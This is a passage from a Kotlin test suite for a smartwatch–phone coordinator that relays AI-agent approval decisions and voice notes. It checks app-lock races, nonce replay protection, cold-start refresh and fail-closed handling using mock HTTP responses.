                    queueStore = OfflineCaptureQueueStore(File(dir, "q-id-race")),
                    serverIdentityProvider = WatchServerIdentityProvider {
                        if (gateEnabled) {
                            identityGate.arriveAndWaitForRelease()
                        }
                        WatchServerIdentitySnapshot(
                            profiles = listOf(profile),
                            serverIdsByUrl = mapOf(profile.urlString to "srv-1"),
                        )
                    },
                )
                coord.trackApproval(tracked, profile, nowSec)

                val req = WatchApprovalDecisionRequest(
                    approvalId = "apr-race-1",
                    decision = WatchApprovalDecision.ALLOW,
                    nonce = "w-nonce-identity-race",
                    sentAtEpochSec = nowSec,
                )
                val task = async { coord.handleApprovalDecision(req, nowEpochSec = nowSec) }
                identityGate.waitUntilArrived()

                // Flip lock checker directly (fail-closed check right before POST)
                lockChecker.setLocked(true)
                identityGate.release()

                val (resp, summary) = task.await()
                assertEquals(WatchApprovalResultStatus.REFUSED_LOCKED, resp.status)
                assertEquals(WatchReachability.LOCKED, summary.reachability)
                assertTrue("POST must NEVER be sent after lock engaged during identity await", transport.recordedRequests.isEmpty())
                assertFalse("Nonce must not be consumed when aborted before POST", coord.isNonceRecorded("w-nonce-identity-race", nowSec))

                // Unlock, re-track approval, and verify normal flow succeeds with the unburned nonce!
                gateEnabled = false
                lockChecker.setLocked(false)
                coord.handleAppLockChanged(isLocked = false, activeProfile = profile, nowEpochSec = nowSec)
                coord.trackApproval(tracked, profile, nowSec)
                val (retryResp, retrySummary) = coord.handleApprovalDecision(req, nowEpochSec = nowSec + 2L)
                assertEquals(WatchApprovalResultStatus.RESOLVED, retryResp.status)
                assertEquals(WatchReachability.ONLINE, retrySummary.reachability)
                assertTrue(retrySummary.pendingApprovals.isEmpty())
                assertEquals(1, transport.recordedRequests.size)
                assertTrue(coord.isNonceRecorded("w-nonce-identity-race", nowSec + 2L))
            }
        }
    }

    @Test
    fun voiceCaptureAbortsAndPreservesNonceWhenLockedDuringVaultLookupAwait() = runTest {
        withTempDirSuspend { dir ->
            val nowSec = 1_750_000_000L
            val profile = makeProfile(name = "Home Server", url = "https://pa.example.com", kind = ServerKind.STANDALONE)
            val vaultGate = AsyncBarrierGate()
            val vaultsJson = """{"vaults":[{"id":"vault-1","name":"Notes"}]}"""
            val transport = MockHeadlessTransport(
                executeHandler = { req, _ ->
                    if (pathOf(req.url) == "/api/notes/vaults") {
                        vaultGate.arriveAndWaitForRelease()
                    }
                    HttpResponse(200, vaultsJson.toByteArray(Charsets.UTF_8))
                },
            )
            val lockChecker = MutableLockChecker(initialLocked = false)
            val queueStore = OfflineCaptureQueueStore(File(dir, "q-voice-race"))
            var hintsUpdated = false
            val coord = WatchPhoneCoordinator(
                transport = transport,
                cookieProvider = StaticWatchSessionCookieProvider("pocketagent_sid=valid"),
                lockChecker = lockChecker,
                queueStore = queueStore,
                serverIdentityProvider = StaticWatchServerIdentityProvider(
                    WatchServerIdentitySnapshot(profiles = listOf(profile)),
                ),
                hintsUpdater = WatchVaultHintsUpdater { _, _, _ -> hintsUpdated = true },
            )
            coord.handleAuthenticatedChanged(true, profile, nowSec)

            val req = WatchVoiceCaptureRequest(
                nonce = "w-voice-race-1",
                destination = WatchCaptureDestination.DAILY_NOTE,
                text = "Should not enqueue after lock",
                sentAtEpochSec = nowSec,
            )
            val task = async { coord.handleVoiceCapture(req, nowEpochSec = nowSec) }
            vaultGate.waitUntilArrived()

            lockChecker.setLocked(true)
            coord.handleAppLockChanged(isLocked = true, activeProfile = profile, nowEpochSec = nowSec)
            vaultGate.release()

            val resp = task.await()
            assertEquals(WatchVoiceCaptureResultStatus.REFUSED_LOCKED, resp.status)
            assertTrue("Must not enqueue voice note after lock engaged", queueStore.allItems().isEmpty())
            assertFalse("Must not cache vault hints after wipe", hintsUpdated)
            assertFalse(coord.isNonceRecorded("w-voice-race-1", nowSec))
        }
    }

    @Test
    fun bridgeApprovalUpsertDismissWidgetSnapshotAndPlannerAllowOnce() = runTest {
        withTempDirSuspend { dir ->
            val nowSec = 1_750_000_000L
            val profile = makeProfile(name = "Home Hub", url = "https://hub.example.com", kind = ServerKind.HUB)
            val capturedBodies = CopyOnWriteArrayList<String>()
            val transport = MockHeadlessTransport(
                executeHandler = { _, _ -> HttpResponse(200, ByteArray(0)) },
                sseHandler = { req, _ ->
                    capturedBodies.add(req.body!!.toString(Charsets.UTF_8))
                    assertEquals("/h/h-1/api/planner/chats/chat-7/approvals/apr-b-1", pathOf(req.url))
                    200
                },
            )
            val hintsProvider = HeadlessTargetHintsProvider {
                HeadlessTargetHints(
                    hosts = listOf(CaptureHostOption(hostId = "h-1", label = "Studio Mac", online = true)),
                )
            }
            val coord = WatchPhoneCoordinator(
                transport = transport,
                cookieProvider = StaticWatchSessionCookieProvider("pocketagent_hub_sid=valid"),
                lockChecker = StaticHeadlessAppLockChecker(locked = false),
                queueStore = OfflineCaptureQueueStore(File(dir, "q-bridge")),
                hintsProvider = hintsProvider,
                serverIdentityProvider = StaticWatchServerIdentityProvider(
                    WatchServerIdentitySnapshot(
                        profiles = listOf(profile),
                        serverIdsByUrl = mapOf(profile.urlString to "hub-id-1"),
                    ),
                ),
            )

            // Widget summary snapshot updates counts cleanly
            val widgetSnap = WidgetSummarySnapshot(
                profileId = profile.id,
                serverName = profile.name,
                serverKind = ServerKind.HUB,
                reachability = WidgetReachability.ONLINE,
                pendingApprovals = 1,
                activeAgents = 4,
                activeCodingAgents = 3,
                activePocketAgents = 1,
                onlineHosts = 2,
                totalHosts = 2,
                fetchedAtEpochMs = nowSec * 1000L,
            )
            val afterWidget = coord.applyWidgetSummarySnapshot(widgetSnap, profile, nowSec)
            assertEquals(WatchReachability.ONLINE, afterWidget.reachability)
            assertEquals(4, afterWidget.runningAgentsCount)
            assertEquals(2, afterWidget.onlineHosts)

            // Bridge approval upsert resolves host label from hints and exposes sanitized card only
            val afterUpsert = coord.upsertBridgeApproval(
                banner = ApprovalBannerPayload(
                    approvalId = "apr-b-1",
                    sessionId = "chat-7",
                    hostId = "h-1",
                    agentKind = NativeApprovalAgentKind.POCKET,
                    url = "#/h/h-1/planner/chat-7",
                ),
                profile = profile,
                serverId = "hub-id-1",
                nowEpochSec = nowSec,
            )
            assertEquals(1, afterUpsert.pendingApprovals.size)
            assertEquals("Studio Mac", afterUpsert.pendingApprovals.first().hostLabel)
            assertEquals(WatchAgentKind.POCKET, afterUpsert.pendingApprovals.first().agentKind)

            // Approving Pocket Agent sends `allow_once` via ApprovalActionExecutor
            val (allowResp, afterAllow) = coord.handleApprovalDecision(
                WatchApprovalDecisionRequest(
                    approvalId = "apr-b-1",
                    decision = WatchApprovalDecision.ALLOW,
                    nonce = "w-nonce-planner-allow",
                    sentAtEpochSec = nowSec,
                ),
                nowEpochSec = nowSec,
            )
            assertEquals(WatchApprovalResultStatus.RESOLVED, allowResp.status)
            assertEquals(listOf("""{"decision":"allow_once"}"""), capturedBodies.toList())
            assertTrue(afterAllow.pendingApprovals.isEmpty())

            // Re-seed and dismiss via bridge
            coord.upsertBridgeApproval(
                banner = ApprovalBannerPayload(
                    approvalId = "apr-b-2",
                    sessionId = "sess-2",
                    hostId = "h-1",
                    agentKind = NativeApprovalAgentKind.CODING,
                    url = "#/h/h-1/s/sess-2",
                ),
                profile = profile,
                serverId = "hub-id-1",
                nowEpochSec = nowSec,
            )
            val afterDismiss = coord.dismissBridgeApproval("apr-b-2", nowSec)
            assertTrue(afterDismiss.pendingApprovals.isEmpty())
            assertTrue(coord.currentTrackedApprovalIds().isEmpty())
        }
    }

    // ---- 10. Cold-Start Wrist Approve/Deny & Fetch-Failure Preservation (PA-381 Review Round 1) ----

    @Test
    fun coldStartApprovalDecisionRefreshesAndForwardsExactlyOnce() = runTest {
        withTempDirSuspend { dir ->
            val nowSec = 1_750_000_000L
            val profile = makeProfile(name = "Home Server", url = "https://pa.example.com", kind = ServerKind.STANDALONE)
            val summaryJson = """
            {
              "needYou": 1,
              "running": 1,
              "unread": 0,
              "idle": 0,
              "queued": 0,
              "byKind": {
                "coding": { "needYou": 1, "running": 1, "unread": 0, "idle": 0 },
                "pocket": { "needYou": 0, "running": 0, "unread": 0 }
              },
              "computedAt": 1750000000000
            }
            """.trimIndent()
            val sessionsJson = """
            {
              "sessions": [
                {
                  "id": "sess-cold-1",
                  "pendingApprovalsCount": 1,
                  "pendingApprovalId": "apr-cold-1"
                }
              ]
            }
            """.trimIndent()

            val postPaths = CopyOnWriteArrayList<String>()
            val transport = MockHeadlessTransport(
                executeHandler = { req, _ ->
                    when (req.method to pathOf(req.url)) {
                        "GET" to "/api/agents/summary" -> HttpResponse(200, summaryJson.toByteArray(Charsets.UTF_8))
                        "GET" to "/api/sessions" -> HttpResponse(200, sessionsJson.toByteArray(Charsets.UTF_8))
                        "POST" to "/api/sessions/sess-cold-1/permissions/apr-cold-1" -> {
                            postPaths.add(pathOf(req.url))
                            val bodyObj = Json.parseToJsonElement(req.body!!.toString(Charsets.UTF_8)).jsonObject
                            assertEquals("allow", (bodyObj["decision"] as JsonPrimitive).contentOrNull)
                            HttpResponse(200, """{"ok":true}""".toByteArray(Charsets.UTF_8))
                        }

                        else -> {
                            fail("Unexpected request ${req.method} ${req.url}")
                            HttpResponse(404, ByteArray(0))
                        }
                    }
                },
            )

            // Fresh coordinator: empty in-memory trackedApprovals (phone app just started by watch).
            val coordinator = WatchPhoneCoordinator(
                transport = transport,
                cookieProvider = StaticWatchSessionCookieProvider("pocketagent_sid=valid"),
                lockChecker = StaticHeadlessAppLockChecker(locked = false),
                queueStore = OfflineCaptureQueueStore(File(dir, "q-cold-ok")),
                serverIdentityProvider = StaticWatchServerIdentityProvider(
                    WatchServerIdentitySnapshot(
                        profiles = listOf(profile),
                        serverIdsByUrl = mapOf(profile.urlString to "srv-cold-1"),
                    ),
                ),
            )
            assertTrue(coordinator.currentTrackedApprovalIds().isEmpty())

            val req = WatchApprovalDecisionRequest(
                approvalId = "apr-cold-1",
                decision = WatchApprovalDecision.ALLOW,
                nonce = "w-nonce-cold-ok-1",
                sentAtEpochSec = nowSec,
            )
            val (resp, updatedSummary) = coordinator.handleApprovalDecision(
                request = req,
                fallbackProfile = profile,
                nowEpochSec = nowSec,
            )

            assertEquals(WatchApprovalResultStatus.RESOLVED, resp.status)
            assertEquals("Allowed.", resp.message)
            assertEquals(listOf("/api/sessions/sess-cold-1/permissions/apr-cold-1"), postPaths.toList())
            assertTrue(updatedSummary.pendingApprovals.isEmpty())
            assertTrue(coordinator.isNonceRecorded("w-nonce-cold-ok-1", nowSec))

            // Replay of the same nonce is still rejected without forwarding a second POST
            val (replayResp, _) = coordinator.handleApprovalDecision(
                request = req,
                fallbackProfile = profile,
                nowEpochSec = nowSec + 2L,
            )
            assertEquals(WatchApprovalResultStatus.DUPLICATE, replayResp.status)
            assertEquals(1, postPaths.size)
        }
    }

    @Test
    fun coldStartApprovalDecisionCoalescesWithInFlightInitialRefresh() = runTest {
        withTempDirSuspend { dir ->
            val nowSec = 1_750_000_000L
            val profile = makeProfile(name = "Home Server", url = "https://pa.example.com", kind = ServerKind.STANDALONE)
            val summaryJson = """{"needYou":1,"running":1,"unread":0,"idle":0,"queued":0,"byKind":{"coding":{"needYou":1,"running":1,"unread":0,"idle":0},"pocket":{"needYou":0,"running":0,"unread":0}},"computedAt":1750000000000}"""
            val sessionsJson = """{"sessions":[{"id":"sess-race-cold","pendingApprovalsCount":1,"pendingApprovalId":"apr-race-cold"}]}"""

            val summaryGate = AsyncBarrierGate()
            val summaryGetCount = java.util.concurrent.atomic.AtomicInteger(0)
            val postCount = java.util.concurrent.atomic.AtomicInteger(0)

            val transport = MockHeadlessTransport(
                executeHandler = { req, _ ->
                    when (req.method to pathOf(req.url)) {
                        "GET" to "/api/agents/summary" -> {
                            summaryGetCount.incrementAndGet()
                            summaryGate.arriveAndWaitForRelease()
                            HttpResponse(200, summaryJson.toByteArray(Charsets.UTF_8))
                        }

                        "GET" to "/api/sessions" -> HttpResponse(200, sessionsJson.toByteArray(Charsets.UTF_8))
                        "POST" to "/api/sessions/sess-race-cold/permissions/apr-race-cold" -> {
                            postCount.incrementAndGet()
                            HttpResponse(200, """{"ok":true}""".toByteArray(Charsets.UTF_8))
                        }

                        else -> HttpResponse(404, ByteArray(0))
                    }
                },
            )

            val coord = WatchPhoneCoordinator(
                transport = transport,
                cookieProvider = StaticWatchSessionCookieProvider("pocketagent_sid=valid"),
                lockChecker = StaticHeadlessAppLockChecker(locked = false),
                queueStore = OfflineCaptureQueueStore(File(dir, "q-cold-coalesce")),
                serverIdentityProvider = StaticWatchServerIdentityProvider(
                    WatchServerIdentitySnapshot(
                        profiles = listOf(profile),
                        serverIdsByUrl = mapOf(profile.urlString to "srv-1"),
                    ),
                ),
            )
            // Simulate PocketAgentApplication.onCreate() -> syncInitialState starting refresh
            coord.handleAppLockChanged(isLocked = false, activeProfile = profile, nowEpochSec = nowSec)
            val initialRefreshTask = async { coord.refreshFromServerOutcome(profile = profile, nowEpochSec = nowSec) }
            summaryGate.waitUntilArrived()

            // Watch decision arrives while initial refresh is still in flight
            val decisionTask = async {
                coord.handleApprovalDecision(
                    request = WatchApprovalDecisionRequest(
                        approvalId = "apr-race-cold",
                        decision = WatchApprovalDecision.DENY,
                        nonce = "w-nonce-cold-coalesce",
                        sentAtEpochSec = nowSec,
                    ),
                    fallbackProfile = profile,
                    nowEpochSec = nowSec,
                )
            }
            summaryGate.release()

            initialRefreshTask.await()
            val (resp, _) = decisionTask.await()
            assertEquals(WatchApprovalResultStatus.RESOLVED, resp.status)
            assertEquals("Denied.", resp.message)
            assertEquals(1, summaryGetCount.get())
            assertEquals(1, postCount.get())
        }
    }

    @Test
    fun coldStartApprovalDecisionFailsClosedWithoutDroppingCardOnRefreshFailureTimeoutOrLock() = runTest {
        withTempDirSuspend { dir ->
            val nowSec = 1_750_000_000L
            val profile = makeProfile(name = "Home Server", url = "https://pa.example.com", kind = ServerKind.STANDALONE)
            val card = WatchPendingApprovalCard.sanitized(
                approvalId = "apr-cold-fail",
                agentKind = WatchAgentKind.CODING,
                hostLabel = "Home Server",
                createdAtEpochSec = nowSec,
            )

            // 1. Refresh failure (HTTP 503): fail closed with ERROR (clearsPendingCardLocally == false) & nonce unburned
            run {
                val failingTransport = MockHeadlessTransport(
                    executeHandler = { req, _ ->
                        assertEquals("GET", req.method)
                        HttpResponse(503, ByteArray(0))
                    },
                )
                val coord = WatchPhoneCoordinator(
                    transport = failingTransport,
                    cookieProvider = StaticWatchSessionCookieProvider("pocketagent_sid=valid"),
                    lockChecker = StaticHeadlessAppLockChecker(locked = false),
                    queueStore = OfflineCaptureQueueStore(File(dir, "q-cold-503")),
                    serverIdentityProvider = StaticWatchServerIdentityProvider(
                        WatchServerIdentitySnapshot(profiles = listOf(profile)),
                    ),
                )
                val (resp, _) = coord.handleApprovalDecision(
                    request = WatchApprovalDecisionRequest(
                        approvalId = "apr-cold-fail",
                        decision = WatchApprovalDecision.ALLOW,
                        nonce = "w-nonce-cold-503",
                        sentAtEpochSec = nowSec,
                    ),
                    fallbackProfile = profile,
                    nowEpochSec = nowSec,
                )
                assertEquals(WatchApprovalResultStatus.ERROR, resp.status)
                assertFalse("Must NOT drop pending card on watch after refresh failure", resp.status.clearsPendingCardLocally)
                assertFalse("Nonce must remain unburned when refresh fails", coord.isNonceRecorded("w-nonce-cold-503", nowSec))
                // Verify watch state preserves the card when applying this response
                val watchState = WatchCompanionState().applySummary(
                    WatchSummaryPayload.create(
                        reachability = WatchReachability.ONLINE,
                        serverLabel = "Home Server",
                        pendingApprovalsCount = 1,
                        pendingApprovals = listOf(card),
                        updatedAtEpochSec = nowSec,
                    ),
                ).applyApprovalResponse(resp, nowEpochSec = nowSec)
                assertEquals(listOf("apr-cold-fail"), watchState.summary.pendingApprovals.map { it.approvalId })
            }

            // 2. Refresh timeout: bounded timeout aborts refresh, fails closed without dropping card or burning nonce
            run {
                val neverCompleting = CompletableDeferred<HttpResponse>()
                val slowTransport = MockHeadlessTransport(
                    executeHandler = { req, _ ->
                        assertEquals("GET", req.method)
                        neverCompleting.await()
                    },
                )
                val coord = WatchPhoneCoordinator(
                    transport = slowTransport,
                    cookieProvider = StaticWatchSessionCookieProvider("pocketagent_sid=valid"),
                    lockChecker = StaticHeadlessAppLockChecker(locked = false),
                    queueStore = OfflineCaptureQueueStore(File(dir, "q-cold-timeout")),
                    serverIdentityProvider = StaticWatchServerIdentityProvider(
                        WatchServerIdentitySnapshot(profiles = listOf(profile)),
                    ),
                    coldStartRefreshTimeoutMs = 200L,
                )
                val (resp, _) = coord.handleApprovalDecision(
                    request = WatchApprovalDecisionRequest(
                        approvalId = "apr-cold-fail",
                        decision = WatchApprovalDecision.ALLOW,
                        nonce = "w-nonce-cold-timeout",
                        sentAtEpochSec = nowSec,
                    ),
                    fallbackProfile = profile,
                    nowEpochSec = nowSec,
                )
                assertEquals(WatchApprovalResultStatus.ERROR, resp.status)
                assertFalse("Must NOT drop pending card on watch after refresh timeout", resp.status.clearsPendingCardLocally)
                assertFalse("Nonce must remain unburned on timeout", coord.isNonceRecorded("w-nonce-cold-timeout", nowSec))
                assertTrue(slowTransport.recordedRequests.none { it.method == "POST" })
            }

            // 3. Locked on cold start: denied immediately WITHOUT calling refresh or POST
            run {
                val noCallTransport = MockHeadlessTransport(
                    executeHandler = { _, _ ->
                        fail("Refresh and POST must NEVER run while App Lock is active")
                        HttpResponse(500, ByteArray(0))
                    },
                )
                val coord = WatchPhoneCoordinator(
                    transport = noCallTransport,
                    cookieProvider = StaticWatchSessionCookieProvider("pocketagent_sid=valid"),
                    lockChecker = StaticHeadlessAppLockChecker(locked = true),
                    queueStore = OfflineCaptureQueueStore(File(dir, "q-cold-locked")),
                    serverIdentityProvider = StaticWatchServerIdentityProvider(
                        WatchServerIdentitySnapshot(profiles = listOf(profile)),
                    ),
                )
                val (resp, summary) = coord.handleApprovalDecision(
                    request = WatchApprovalDecisionRequest(
                        approvalId = "apr-cold-fail",
                        decision = WatchApprovalDecision.ALLOW,
                        nonce = "w-nonce-cold-locked",
                        sentAtEpochSec = nowSec,
                    ),
                    fallbackProfile = profile,
                    nowEpochSec = nowSec,
                )
                assertEquals(WatchApprovalResultStatus.REFUSED_LOCKED, resp.status)
                assertEquals(WatchReachability.LOCKED, summary.reachability)
                assertTrue(noCallTransport.recordedRequests.isEmpty())
            }
        }
    }

    @Test
    fun failedApprovalsFetchPreservesPreviousTrackedListAndStillEnforcesExpiry() = runTest {
        withTempDirSuspend { dir ->
            val nowSec = 1_750_000_000L
            val profile = makeProfile(name = "Home Server", url = "https://pa.example.com", kind = ServerKind.STANDALONE)
            val summaryJson = """{"needYou":1,"running":1,"unread":0,"idle":0,"queued":0,"byKind":{"coding":{"needYou":1,"running":1,"unread":0,"idle":0},"pocket":{"needYou":0,"running":0,"unread":0}},"computedAt":1750000000000}"""
            val sessionsJson = """{"sessions":[{"id":"sess-keep","pendingApprovalsCount":1,"pendingApprovalId":"apr-keep-1"}]}"""

            var failSessionsFetch = false
            val transport = MockHeadlessTransport(
                executeHandler = { req, _ ->
                    when (req.method to pathOf(req.url)) {
                        "GET" to "/api/agents/summary" -> HttpResponse(200, summaryJson.toByteArray(Charsets.UTF_8))
                        "GET" to "/api/sessions" -> {
                            if (failSessionsFetch) {
                                HttpResponse(502, ByteArray(0))
                            } else {
                                HttpResponse(200, sessionsJson.toByteArray(Charsets.UTF_8))
                            }
                        }

                        "POST" to "/api/sessions/sess-keep/permissions/apr-keep-1" ->
                            HttpResponse(200, """{"ok":true}""".toByteArray(Charsets.UTF_8))

                        else -> HttpResponse(404, ByteArray(0))
                    }
                },
            )

            val coord = WatchPhoneCoordinator(
                transport = transport,
                cookieProvider = StaticWatchSessionCookieProvider("pocketagent_sid=valid"),
                lockChecker = StaticHeadlessAppLockChecker(locked = false),
                queueStore = OfflineCaptureQueueStore(File(dir, "q-preserve")),
                serverIdentityProvider = StaticWatchServerIdentityProvider(
                    WatchServerIdentitySnapshot(
                        profiles = listOf(profile),
                        serverIdsByUrl = mapOf(profile.urlString to "srv-keep"),
                    ),
                ),
            )

            // Initial authoritative refresh populates apr-keep-1
            val initial = coord.refreshFromServerOutcome(profile = profile, nowEpochSec = nowSec)
            assertTrue(initial is WatchRefreshResult.Refreshed && initial.approvalsAuthoritative)
            assertEquals(setOf("apr-keep-1"), coord.currentTrackedApprovalIds())

            // Next refresh fails on /api/sessions -> previous tracked list MUST be preserved!
            failSessionsFetch = true
            val failedRefresh = coord.refreshFromServerOutcome(profile = profile, nowEpochSec = nowSec + 10L)
            assertTrue(failedRefresh is WatchRefreshResult.Refreshed && !failedRefresh.approvalsAuthoritative)
            assertEquals(setOf("apr-keep-1"), coord.currentTrackedApprovalIds())
            assertEquals(listOf("apr-keep-1"), failedRefresh.summary.pendingApprovals.map { it.approvalId })

            // Preserved card is STILL subject to 120 s expiry check
            val (expiredResp, _) = coord.handleApprovalDecision(
                request = WatchApprovalDecisionRequest(
                    approvalId = "apr-keep-1",
                    decision = WatchApprovalDecision.ALLOW,
                    nonce = "w-nonce-keep-exp",
                    sentAtEpochSec = nowSec - 125L,
                ),
                nowEpochSec = nowSec + 10L,
            )
            assertEquals(WatchApprovalResultStatus.EXPIRED, expiredResp.status)

            // Fresh decision within 120 s still resolves cleanly
            val (okResp, afterOk) = coord.handleApprovalDecision(
                request = WatchApprovalDecisionRequest(
                    approvalId = "apr-keep-1",
                    decision = WatchApprovalDecision.ALLOW,
                    nonce = "w-nonce-keep-ok",
                    sentAtEpochSec = nowSec + 10L,
                ),
                nowEpochSec = nowSec + 12L,
            )
            assertEquals(WatchApprovalResultStatus.RESOLVED, okResp.status)
            assertTrue(afterOk.pendingApprovals.isEmpty())
        }
    }
}
